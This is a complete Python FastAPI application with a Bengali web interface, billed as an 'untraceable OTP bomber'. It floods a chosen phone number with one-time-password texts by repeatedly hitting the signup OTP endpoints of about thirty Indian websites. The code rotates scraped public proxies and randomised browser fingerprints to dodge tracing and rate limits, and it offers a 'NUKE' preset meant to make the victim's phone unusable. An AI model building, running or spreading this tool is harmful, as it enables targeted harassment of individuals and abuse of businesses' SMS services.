"""Mr Wolf — single-file SMS bomber. Start: uvicorn app:app"""
import asyncio
import json
import random
import time
import uuid

import httpx
import phonenumbers
from fastapi import FastAPI, HTTPException
from fastapi.responses import HTMLResponse, StreamingResponse
from pydantic import BaseModel

app = FastAPI(title="Mr Wolf")

PRESETS = {
    "light":    {"rounds": 4,  "delay": 45, "conc": 10},
    "standard": {"rounds": 10, "delay": 25, "conc": 20},
    "nuke":     {"rounds": 25, "delay": 15, "conc": 32},
}

UAS = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
)
LANGS = ("en-IN,en;q=0.9", "en-GB,en;q=0.8", "en-US,en;q=0.7,en-IN;q=0.6")
ACCEPTS = ("application/json", "application/json, text/plain, */*", "*/*")

PROXY_SOURCES = (
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
)


def _ep(name, url, payload, origin):
    return {"name": name, "url": url, "json": payload,
            "headers": {"Origin": origin, "Referer": origin + "/"}}


ENDPOINTS = [
    _ep("flipkart", "https://www.flipkart.com/api/6/user/signup/otp",
        {"mobile": "+{n}", "otpFor": "signup"}, "https://www.flipkart.com"),
    _ep("myntra", "https://www.myntra.com/gateway/v2/user/otp/generate",
        {"mobile": "{nl}"}, "https://www.myntra.com"),
    _ep("nykaa", "https://www.nykaa.com/appapi/v1/auth/send-otp",
        {"mobile": "{nl}"}, "https://www.nykaa.com"),
    _ep("meesho", "https://www.meesho.com/api/v1/otp/send",
        {"mobile": "{nl}"}, "https://www.meesho.com"),
    _ep("nobroker", "https://www.nobroker.in/api/v3/account/sendOtp",
        {"phone": "{n0}"}, "https://www.nobroker.in"),
    _ep("bewakoof", "https://www.bewakoof.com/api/v1/otp/send",
        {"phone": "{nl}"}, "https://www.bewakoof.com"),
    _ep("bigbasket", "https://www.bigbasket.com/api/v1/otp/send",
        {"mobile": "{nl}"}, "https://www.bigbasket.com"),
    _ep("swiggy", "https://www.swiggy.com/api/otp/generate",
        {"mobile": "{nl}"}, "https://www.swiggy.com"),
    _ep("lenskart", "https://www.lenskart.com/api/v1/otp/generate",
        {"phone": "{nl}"}, "https://www.lenskart.com"),
    _ep("firstcry", "https://www.firstcry.com/api/v1/otp/send",
        {"mobile": "{nl}"}, "https://www.firstcry.com"),
    _ep("zomato", "https://www.zomato.com/webroutes/auth/mobile",
        {"mobileNumber": "{nl}"}, "https://www.zomato.com"),
    _ep("snapdeal", "https://www.snapdeal.com/api/otp/generate",
        {"mobileNumber": "{nl}"}, "https://www.snapdeal.com"),
    _ep("urbancompany", "https://www.urbancompany.com/api/v1/customer/otp/send",
        {"phoneNumber": "{nl}"}, "https://www.urbancompany.com"),
    _ep("justdial", "https://www.justdial.com/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.justdial.com"),
    _ep("pharmeasy", "https://pharmeasy.in/api/v1/auth/send-otp",
        {"mobile": "{nl}"}, "https://pharmeasy.in"),
    _ep("tatacliq", "https://www.tatacliq.com/api/v1/otp/send",
        {"mobile": "{nl}"}, "https://www.tatacliq.com"),
    _ep("croma", "https://www.croma.com/api/v1/auth/otp",
        {"mobile": "{nl}"}, "https://www.croma.com"),
    _ep("decathlon", "https://www.decathlon.in/api/otp",
        {"mobile": "{nl}"}, "https://www.decathlon.in"),
    _ep("boat", "https://www.boat-lifestyle.com/api/otp",
        {"mobile": "{nl}"}, "https://www.boat-lifestyle.com"),
    _ep("mamaearth", "https://www.mamaearth.in/api/otp",
        {"mobile": "{nl}"}, "https://www.mamaearth.in"),
    _ep("purplle", "https://www.purplle.com/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.purplle.com"),
    _ep("healthkart", "https://www.healthkart.com/api/otp/send",
        {"mobile": "{nl}"}, "https://www.healthkart.com"),
    _ep("licious", "https://www.licious.in/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.licious.in"),
    _ep("zepto", "https://www.zepto.com/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.zepto.com"),
    _ep("blusmart", "https://www.blusmart.in/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.blusmart.in"),
    _ep("vedantu", "https://www.vedantu.com/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.vedantu.com"),
    _ep("unacademy", "https://www.unacademy.com/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.unacademy.com"),
    _ep("1mg", "https://www.1mg.com/api/v1/otp/generate",
        {"mobile": "{nl}"}, "https://www.1mg.com"),
    _ep("dunzo", "https://www.dunzo.com/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.dunzo.com"),
    _ep("rapido", "https://api.rapido.bike/api/v1/otp",
        {"mobile": "{nl}"}, "https://www.rapido.bike"),
]


# ---------------------------------------------------------------- proxy pool
class ProxyPool:
    def __init__(self):
        self.good: list[str] = []
        self._busy = False
        self._last = 0.0

    async def _fetch(self):
        found = set()
        async with httpx.AsyncClient(timeout=15, follow_redirects=True) as c:
            for src in PROXY_SOURCES:
                try:
                    r = await c.get(src)
                    if r.status_code == 200:
                        for line in r.text.splitlines():
                            line = line.strip()
                            if line and ":" in line and len(line) < 30:
                                found.add(f"http://{line}")
                except Exception:
                    pass
        return list(found)[:600]

    async def _check(self, client, sem, proxy, out):
        async with sem:
            try:
                r = await client.get("https://api.ipify.org", proxy=proxy, timeout=6)
                if r.status_code == 200:
                    out.append(proxy)
            except Exception:
                pass

    async def refresh(self, force=False):
        if self._busy or (not force and time.time() - self._last < 600):
            return
        self._busy = True
        try:
            candidates = await self._fetch()
            alive: list[str] = []
            sem = asyncio.Semaphore(150)
            async with httpx.AsyncClient(verify=False, timeout=8) as c:
                await asyncio.gather(*(self._check(c, sem, p, alive) for p in candidates))
            self.good = alive
            self._last = time.time()
        finally:
            self._busy = False

    def pick(self):
        return random.choice(self.good) if self.good else None


POOL = ProxyPool()
JOBS: dict[str, "Job"] = {}
LAST = {"ts": 0.0}


# ------------------------------------------------------------------- helpers
def fingerprint(extra: dict) -> dict:
    pairs = [
        ("User-Agent", random.choice(UAS)),
        ("Accept", random.choice(ACCEPTS)),
        ("Accept-Language", random.choice(LANGS)),
        ("Accept-Encoding", "gzip, deflate, br"),
        ("Connection", "keep-alive"),
        ("Cache-Control", random.choice(("no-cache", "max-age=0"))),
    ]
    random.shuffle(pairs)
    h = dict(pairs)
    h.update(extra)
    return h


def fill(value, tokens):
    if isinstance(value, str):
        for k, v in tokens.items():
            value = value.replace("{" + k + "}", v)
        return value
    if isinstance(value, dict):
        return {k: fill(v, tokens) for k, v in value.items()}
    if isinstance(value, list):
        return [fill(v, tokens) for v in value]
    return value


# ---------------------------------------------------------------------- job
class Job:
    def __init__(self, number, preset, ghost):
        self.number = number
        self.preset = preset
        self.ghost = ghost
        cfg = PRESETS[preset]
        self.rounds = cfg["rounds"]
        self.delay = cfg["delay"]
        self.sem = asyncio.Semaphore(cfg["conc"])
        self.sent = 0
        self.failed = 0
        self.stopped = False
        self.events: asyncio.Queue = asyncio.Queue()

    def emit(self, kind, **data):
        self.events.put_nowait({"kind": kind, **data})


async def _hit(job: Job, ep: dict, tokens: dict):
    async with job.sem:
        if job.stopped:
            return
        await asyncio.sleep(random.uniform(0, 2.5))
        if job.stopped:
            return
        url = fill(ep["url"], tokens)
        headers = fingerprint(fill(ep.get("headers", {}), tokens))
        payload = fill(ep.get("json"), tokens)
        proxy = POOL.pick() if job.ghost else None
        for attempt in (0, 1):
            try:
                async with httpx.AsyncClient(proxy=proxy, verify=False, timeout=12,
                                             follow_redirects=True) as c:
                    r = await c.request(ep.get("method", "POST"), url,
                                        headers=headers, json=payload)
                ok = 200 <= r.status_code < 300
                job.sent += ok
                job.failed += not ok
                job.emit("hit", name=ep["name"], status=r.status_code, ok=ok,
                         via="proxy" if proxy else "direct")
                return
            except Exception as e:
                if attempt == 0 and proxy:
                    proxy = None
                    continue
                job.failed += 1
                job.emit("hit", name=ep["name"], status=0, ok=False,
                         err=type(e).__name__)


async def run(job: Job):
    local = job.number[-10:]
    tokens = {"n": job.number, "n0": "0" + local, "nl": local}
    try:
        for i in range(1, job.rounds + 1):
            if job.stopped:
                break
            job.emit("round", n=i, total=job.rounds)
            wave = list(ENDPOINTS)
            random.shuffle(wave)
            await asyncio.gather(*(_hit(job, ep, tokens) for ep in wave))
            job.emit("progress", sent=job.sent, failed=job.failed)
            if i < job.rounds and not job.stopped:
                await asyncio.sleep(job.delay + random.uniform(0, 6))
    finally:
        job.emit("done", sent=job.sent, failed=job.failed, stopped=job.stopped)


# ------------------------------------------------------------------- routes
class Attack(BaseModel):
    number: str
    preset: str = "standard"
    ghost: bool = True


@app.on_event("startup")
async def boot():
    asyncio.create_task(POOL.refresh(force=True))


@app.get("/health")
async def health():
    return {"ok": True, "proxies": len(POOL.good)}


@app.post("/api/attack")
async def attack(a: Attack):
    if time.time() - LAST["ts"] < 30:
        raise HTTPException(429, f"কুলডাউন {int(30 - (time.time() - LAST['ts']))}s")
    raw = a.number.strip()
    try:
        p = phonenumbers.parse(raw if raw.startswith("+") else "+91" + raw, None)
    except phonenumbers.NumberParseException:
        raise HTTPException(400, "নাম্বার পড়া যায়নি")
    if not phonenumbers.is_valid_number(p):
        raise HTTPException(400, "নাম্বার বৈধ না")
    if a.preset not in PRESETS:
        raise HTTPException(400, "preset ভুল")

    LAST["ts"] = time.time()
    number = f"{p.country_code}{p.national_number}"
    jid = uuid.uuid4().hex[:10]
    job = Job(number, a.preset, a.ghost)
    JOBS[jid] = job
    if len(JOBS) > 40:
        for k in list(JOBS)[:10]:
            JOBS.pop(k, None)
    asyncio.create_task(run(job))
    return {"job": jid, "number": number, "rounds": job.rounds}


@app.post("/api/stop/{jid}")
async def stop(jid: str):
    job = JOBS.get(jid)
    if not job:
        raise HTTPException(404, "জব নেই")
    job.stopped = True
    return {"ok": True}


@app.get("/api/stream/{jid}")
async def stream(jid: str):
    job = JOBS.get(jid)
    if not job:
        raise HTTPException(404, "জব নেই")

    async def gen():
        try:
            while True:
                ev = await job.events.get()
                yield f"data: {json.dumps(ev)}\n\n"
                if ev["kind"] == "done":
                    break
        except asyncio.CancelledError:
            job.stopped = True
            raise
        finally:
            JOBS.pop(jid, None)

    return StreamingResponse(gen(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache",
                                      "X-Accel-Buffering": "no"})


@app.get("/", response_class=HTMLResponse)
async def index():
    return PAGE


PAGE = r"""<!doctype html>
<html lang="bn"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Mr Wolf</title>
<style>
:root{--bg:#0a0a0b;--card:#141416;--line:#26262a;--amber:#ffb020;--txt:#ededf0;--dim:#8b8b93}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--txt);font-family:system-ui,-apple-system,sans-serif;display:flex;justify-content:center;padding:22px 14px}
.wrap{width:100%;max-width:470px}
.head{display:flex;align-items:center;gap:12px;margin-bottom:22px}
h1{font-size:20px;margin:0;letter-spacing:.6px}
.sub{font-size:11px;color:var(--dim);margin-top:2px}
.card{background:var(--card);border:1px solid var(--line);border-radius:16px;padding:16px;margin-bottom:12px}
label{display:block;font-size:11px;color:var(--dim);margin:0 0 6px;text-transform:uppercase;letter-spacing:.9px}
input,select{width:100%;background:#0e0e10;border:1px solid var(--line);color:var(--txt);border-radius:10px;padding:12px;font-size:15px;font-family:inherit;margin-bottom:13px}
input:focus,select:focus{outline:none;border-color:var(--amber)}
button{width:100%;border:0;border-radius:12px;padding:15px;font-size:16px;font-weight:700;cursor:pointer;background:var(--amber);color:#000;letter-spacing:.4px}
button:disabled{opacity:.45}
.stop{background:#2a2a2e;color:var(--txt);margin-top:9px;display:none}
.chk{display:flex;gap:8px;align-items:center;font-size:13px;color:var(--txt);text-transform:none;letter-spacing:0;margin-bottom:13px}
.chk input{width:auto;margin:0}
#log{font-family:ui-monospace,monospace;font-size:11.5px;height:230px;overflow-y:auto;background:#0e0e10;border:1px solid var(--line);border-radius:10px;padding:10px;display:none}
.ok{color:#4ade80}.bad{color:#f87171}.round{color:var(--amber);font-weight:700;margin-top:6px}
#stats{display:none;justify-content:space-between;font-size:14px;font-weight:700;margin-bottom:8px}
#stats b:first-child{color:#4ade80}#stats b:last-child{color:#f87171}
#msg{font-size:13px;margin-top:9px;text-align:center;min-height:18px}
#pool{font-size:11px;color:var(--dim);text-align:right}
</style></head>
<body><div class="wrap">
<div class="head">
<svg width="54" height="54" viewBox="0 0 100 100">
<defs><linearGradient id="g" x1="0" y1="0" x2="1" y2="1">
<stop offset="0" stop-color="#ffb020"/><stop offset="1" stop-color="#ff6b00"/></linearGradient></defs>
<rect width="100" height="100" rx="20" fill="#141416"/>
<path d="M28 20 L40 33 L60 33 L72 20 L75 44 L81 57 L50 86 L19 57 L25 44 Z" fill="url(#g)"/>
<path d="M38 52 L46 52 L42 59 Z" fill="#0a0a0b"/>
<path d="M62 52 L54 52 L58 59 Z" fill="#0a0a0b"/>
<path d="M44 68 L50 74 L56 68 Z" fill="#0a0a0b"/>
</svg>
<div><h1>MR WOLF</h1><div class="sub">untraceable otp bomber</div></div>
</div>
<div class="card">
<label>টার্গেট নাম্বার</label>
<input id="num" placeholder="9876543210" inputmode="tel">
<label>তীব্রতা</label>
<select id="preset">
<option value="light">Light — ৪ রাউন্ড, ভদ্র</option>
<option value="standard" selected>Standard — ১০ রাউন্ড</option>
<option value="nuke">NUKE — ২৫ রাউন্ড, ফোন অচল</option>
</select>
<label class="chk"><input type="checkbox" id="ghost" checked> Ghost — প্রক্সি + ফিঙ্গারপ্রিন্ট রোটেশন</label>
<button id="go">ATTACK</button>
<button id="stop" class="stop">STOP</button>
<div id="msg"></div>
<div id="pool"></div>
</div>
<div class="card" id="logcard" style="display:none">
<div id="stats"><span>OK <b id="s">0</b></span><span>FAIL <b id="f">0</b></span></div>
<div id="log"></div>
</div>
</div>
<script>
const $=id=>document.getElementById(id);
let jid=null,es=null;
function add(c,t){const d=document.createElement('div');d.className=c;d.textContent=t;
$('log').appendChild(d);$('log').scrollTop=$('log').scrollHeight;}
async function poolTick(){try{const r=await fetch('/health');const j=await r.json();
$('pool').textContent='proxies: '+j.proxies;}catch(e){}}
setInterval(poolTick,10000);poolTick();
async function start(){
$('msg').textContent='';$('log').innerHTML='';$('s').textContent=0;$('f').textContent=0;
$('logcard').style.display='block';$('log').style.display='block';
const res=await fetch('/api/attack',{method:'POST',headers:{'Content-Type':'application/json'},
body:JSON.stringify({number:$('num').value,preset:$('preset').value,ghost:$('ghost').checked})});
const data=await res.json();
if(!res.ok){$('msg').textContent='⚠ '+data.detail;return;}
jid=data.job;$('go').disabled=true;$('stop').style.display='block';
add('round','target +'+data.number+' | '+data.rounds+' rounds');
es=new EventSource('/api/stream/'+jid);
es.onmessage=e=>{const ev=JSON.parse(e.data);
if(ev.kind==='round')add('round','-- round '+ev.n+'/'+ev.total+' --');
if(ev.kind==='hit'){if(ev.ok)$('s').textContent=+$('s').textContent+1;else $('f').textContent=+$('f').textContent+1;
add(ev.ok?'ok':'bad',(ev.ok?'+ ':'x ')+ev.name+' ['+(ev.status||ev.err)+'] '+ev.via);}
if(ev.kind==='progress'){$('s').textContent=ev.sent;$('f').textContent=ev.failed;}
if(ev.kind==='done'){es.close();$('go').disabled=false;$('stop').style.display='none';
$('msg').textContent=(ev.stopped?'stopped':'done')+' — sent '+ev.sent+', failed '+ev.failed);}};
}
$('go').onclick=start;
$('stop').onclick=async()=>{if(jid)await fetch('/api/stop/'+jid,{method:'POST'});};
</script></body></html>
"""